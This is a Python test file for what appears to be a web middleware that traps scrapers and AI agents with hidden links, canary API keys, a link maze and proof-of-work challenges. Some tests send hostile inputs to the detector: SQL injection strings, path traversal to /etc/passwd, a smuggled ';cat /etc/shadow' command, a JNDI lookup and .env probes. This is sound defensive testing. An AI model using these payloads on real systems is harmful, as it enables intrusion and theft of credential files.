import io
import logging
import re
import unittest

from sirensong import Config, SirenSong, crypto
from sirensong.scoring import attack_signatures

SECRET = b"x" * 48
BROWSER = {
    "HTTP_USER_AGENT": "Mozilla/5.0 Chrome/131.0 Safari/537.36",
    "HTTP_ACCEPT_LANGUAGE": "en-US", "HTTP_SEC_FETCH_MODE": "navigate",
}


def backend(environ, start_response):
    if environ["PATH_INFO"] == "/":
        start_response("200 OK", [("Content-Type", "text/html"), ("Content-Length", "26")])
        return [b"<html><body>hi</body></html>"]
    if environ["PATH_INFO"] == "/api":
        start_response("200 OK", [("Content-Type", "application/json")])
        return [b'{"ok":true}']
    start_response("404 Not Found", [("Content-Type", "text/plain")])
    return [b"nf"]


def call(mw, path="/", ip="1.2.3.4", query="", headers=None):
    env = {"REQUEST_METHOD": "GET", "PATH_INFO": path, "QUERY_STRING": query,
           "REMOTE_ADDR": ip, "wsgi.input": io.BytesIO(), **BROWSER, **(headers or {})}
    out = {}

    def sr(status, hdrs, exc_info=None):
        out["status"], out["headers"] = status, dict(hdrs)
    body = b"".join(mw(env, sr))
    return int(out["status"].split()[0]), out["headers"], body.decode()


class Base(unittest.TestCase):
    def setUp(self):
        logging.getLogger("sirensong").setLevel(logging.CRITICAL)
        self.mw = SirenSong(backend, SECRET, block_mode="403", pow_difficulty=8)


class TestCrypto(unittest.TestCase):
    def test_canary_roundtrip_and_forgery(self):
        tok = crypto.make_canary(SECRET, "abc", 1000)
        self.assertEqual(crypto.verify_canary(SECRET, tok), "abc")
        self.assertIsNone(crypto.verify_canary(SECRET, tok[:-1] + "0" if tok[-1] != "0" else tok[:-1] + "1"))
        self.assertIsNone(crypto.verify_canary(b"y" * 48, tok))

    def test_pow(self):
        ch = crypto.make_challenge(SECRET, "cid", 8, 60, 1000)
        sol = crypto.solve_pow(ch)
        self.assertTrue(crypto.verify_pow(SECRET, sol, "cid", 1000))
        self.assertFalse(crypto.verify_pow(SECRET, sol, "other", 1000))   # bound to client
        self.assertFalse(crypto.verify_pow(SECRET, sol, "cid", 2000))     # expired
        self.assertFalse(crypto.verify_pow(SECRET, "garbage", "cid", 1000))


class TestHumans(Base):
    def test_normal_browsing_untouched_except_hidden_bait(self):
        for _ in range(5):
            code, h, body = call(self.mw, "/")
            self.assertEqual(code, 200)
        self.assertIn("aria-hidden", body)
        self.assertEqual(int(h["Content-Length"]), len(body.encode()))

    def test_non_html_not_modified(self):
        code, _, body = call(self.mw, "/api")
        self.assertEqual((code, body), (200, '{"ok":true}'))

    def test_robots_disallows_trap(self):
        code, _, body = call(self.mw, "/robots.txt")
        self.assertEqual(code, 200)
        self.assertIn("Disallow: /__s/", body)


class TestAgents(Base):
    def test_following_hidden_link_flags_and_attributes(self):
        _, _, page = call(self.mw, "/", ip="10.0.0.1")              # scraper reads page
        link = re.search(r'href="(/__s/[^"]+)"', page).group(1)
        code, _, maze = call(self.mw, link, ip="10.0.0.99")          # agent on another IP follows it
        self.assertEqual(code, 200)                                   # silent: looks like real content
        self.assertIn("/__s/", maze)
        # both the follower AND the original scraper are now blocked
        self.assertEqual(call(self.mw, "/", ip="10.0.0.99")[0], 403)
        self.assertEqual(call(self.mw, "/", ip="10.0.0.1")[0], 403)
        self.assertEqual(call(self.mw, "/", ip="10.0.0.2")[0], 200)  # bystander unaffected

    def test_stolen_canary_key_is_detected_on_use(self):
        _, _, page = call(self.mw, "/", ip="10.1.0.1")
        key = re.search(r"sk_live_\S+", page).group(0).rstrip("-> ")
        code, _, _ = call(self.mw, "/api", ip="10.1.0.50", headers={"HTTP_AUTHORIZATION": f"Bearer {key}"})
        self.assertEqual(code, 403)
        self.assertEqual(call(self.mw, "/", ip="10.1.0.1")[0], 403)

    def test_forged_canary_key_ignored(self):
        code, _, _ = call(self.mw, "/api", headers={"HTTP_AUTHORIZATION": "Bearer sk_live_" + "a" * 16 + ".1.bbbbbbbbbbbbbbbb"})
        self.assertEqual(code, 200)

    def test_maze_is_deterministic_and_infinite(self):
        mw = SirenSong(backend, SECRET)  # maze mode
        _, _, a = call(mw, "/__s/x/docs", ip="9.9.9.9")
        _, _, b = call(mw, "/__s/x/docs", ip="9.9.9.9")
        strip = lambda s: re.sub(r"[0-9a-f]{16}\.\d+\.[0-9a-f]{16}", "T", s)
        self.assertEqual(strip(a), strip(b))
        links = re.findall(r'href="(/__s/[^"]+)"', a)
        self.assertGreaterEqual(len(links), 10)
        _, _, deeper = call(mw, links[0], ip="9.9.9.9")
        self.assertIn("/__s/", deeper)

    def test_exploit_payloads_escalate(self):
        call(self.mw, "/search", query="q=1' OR '1'='1", ip="7.7.7.7")
        code, _, body = call(self.mw, "/", ip="7.7.7.7")
        self.assertEqual(code, 429)                                   # challenged
        self.assertIn("crypto.subtle", body)
        call(self.mw, "/x", query="f=../../etc/passwd&c=;cat /etc/shadow", ip="7.7.7.7")
        call(self.mw, "/.env", ip="7.7.7.7")
        self.assertEqual(call(self.mw, "/", ip="7.7.7.7")[0], 403)

    def test_fuzzing_404s_trigger_challenge_and_pow_clears_it(self):
        for i in range(12):
            call(self.mw, f"/probe{i}", ip="5.5.5.5")
        code, _, page = call(self.mw, "/", ip="5.5.5.5")
        self.assertEqual(code, 429)
        ch = re.search(r'const c="([^"]+)"', page).group(1)
        sol = crypto.solve_pow(ch)
        code, h, _ = call(self.mw, "/", ip="5.5.5.5", headers={"HTTP_COOKIE": f"__sirensong_pow={sol}"})
        self.assertEqual(code, 200)
        clr = re.search(r"__sirensong_clr=([^;]+)", h["Set-Cookie"]).group(1)
        code, _, _ = call(self.mw, "/", ip="5.5.5.5", headers={"HTTP_COOKIE": f"__sirensong_clr={clr}"})
        self.assertEqual(code, 200)
        # clearance is bound to the client: can't be shared across a botnet
        for i in range(12):
            call(self.mw, f"/probe{i}", ip="6.6.6.6")
        code, _, _ = call(self.mw, "/", ip="6.6.6.6", headers={"HTTP_COOKIE": f"__sirensong_clr={clr}"})
        self.assertEqual(code, 429)

    def test_lru_bound(self):
        mw = SirenSong(backend, SECRET, Config(max_clients=50))
        for i in range(500):
            call(mw, "/api", ip=f"10.9.{i // 256}.{i % 256}")
        self.assertLessEqual(len(mw.scorer._clients), 50)


class TestSignatures(unittest.TestCase):
    def test_detects(self):
        self.assertIn("sqli", attack_signatures("/s", "q=1%20UNION%20SELECT%20pass"))
        self.assertIn("traversal", attack_signatures("/f", "p=%252e%252e%252fetc%252fpasswd".replace("%252e%252e%252f", "..%2f")))
        self.assertIn("ssti_jndi", attack_signatures("/", "x=${jndi:ldap://e/a}"))
        self.assertIn("recon", attack_signatures("/.git/config", ""))

    def test_benign(self):
        self.assertEqual(attack_signatures("/products/shoes", "size=10&color=red"), [])


if __name__ == "__main__":
    unittest.main()
